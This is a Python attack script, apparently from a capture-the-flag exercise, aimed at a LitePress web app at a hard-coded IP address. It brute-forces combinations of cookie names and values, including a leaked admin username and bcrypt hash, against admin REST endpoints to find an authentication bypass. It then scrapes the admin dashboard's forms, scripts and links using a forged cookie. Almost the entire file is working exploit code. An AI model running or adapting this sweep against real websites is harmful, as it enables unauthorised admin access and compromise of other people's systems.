# -*- coding: utf-8 -*-
"""Full cookie matrix against REST admin handlers + dump dashboard HTML."""
import requests, re, hashlib, base64

B = "http://110.42.47.164:32092"
OPT = B + "/lp-json/lp/v2/admin/options"
STA = B + "/lp-json/lp/v2/admin/stats"

def get(url, cookies=None, params=None):
    for _ in range(3):
        try:
            return requests.get(url, cookies=cookies, params=params, timeout=20,
                                allow_redirects=False)
        except Exception:
            pass
    return None

USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"
NAMES = ["lp_auth", "lp_admin", "lp_session", "lp_token", "lp_user", "lp_role",
         "lp_logged_in", "lp_login", "lp_uid", "lp_pass", "lp_key", "lp_sig",
         "litepress_admin", "litepress_auth", "litepress_session", "litepress_token",
         "admin", "auth", "admin_auth", "session", "token", "user", "uid", "logged_in",
         "is_admin", "role", "PHPSESSID", "lp_credential", "lp_admin_token", "lp_is_admin",
         "lp_authenticated", "authenticated", "lp_signed", "lp_remember", "remember",
         "lp_account", "account", "admin_session"]
VALUES = ["1", "true", "yes", "on", "admin", USER, HASH, "0", "litepress", "LitePress",
          "isctf", "ISCTF", "blueshark"]

print("=== sweep %d names x %d values on both admin REST routes" % (len(NAMES), len(VALUES)))
hits = 0
for url in (OPT, STA):
    for n in NAMES:
        for v in VALUES:
            r = get(url, cookies={n: v})
            if r is None or r.status_code == 403:
                continue
            hits += 1
            print("  *** %-40s %s=%r -> %s %r" % (url.split("/v2/")[1], n, v[:20],
                                                 r.status_code, r.text[:400]))
print("  hits=%d" % hits)

print("\n=== dashboard HTML forms/links")
r = get(B + "/admin", cookies={"lp_auth": "1"})
forms = re.findall(r"<form[\s\S]{0,600}?</form>", r.text, re.I)
print("  forms found: %d" % len(forms))
for f in forms:
    print("   ", re.sub(r"\s+", " ", f)[:600])
print("  inputs:", re.findall(r'<input[^>]*>', r.text))
print("  textareas:", re.findall(r'<textarea[^>]*>', r.text))
print("  selects:", re.findall(r'<select[\s\S]{0,300}?</select>', r.text))
print("  buttons:", re.findall(r'<button[^>]*>.*?</button>', r.text))
print("\n  <main> section:")
m = re.search(r"<main[\s\S]*?</main>", r.text)
print(re.sub(r"\s+", " ", m.group(0)) if m else "NONE")
print("\n  scripts:", re.findall(r"<script[\s\S]*?</script>", r.text)[:3])
print("\n  all hrefs:", sorted(set(re.findall(r'href="([^"]*)"', r.text))))
print("  all action=:", sorted(set(re.findall(r'action="([^"]*)"', r.text))))
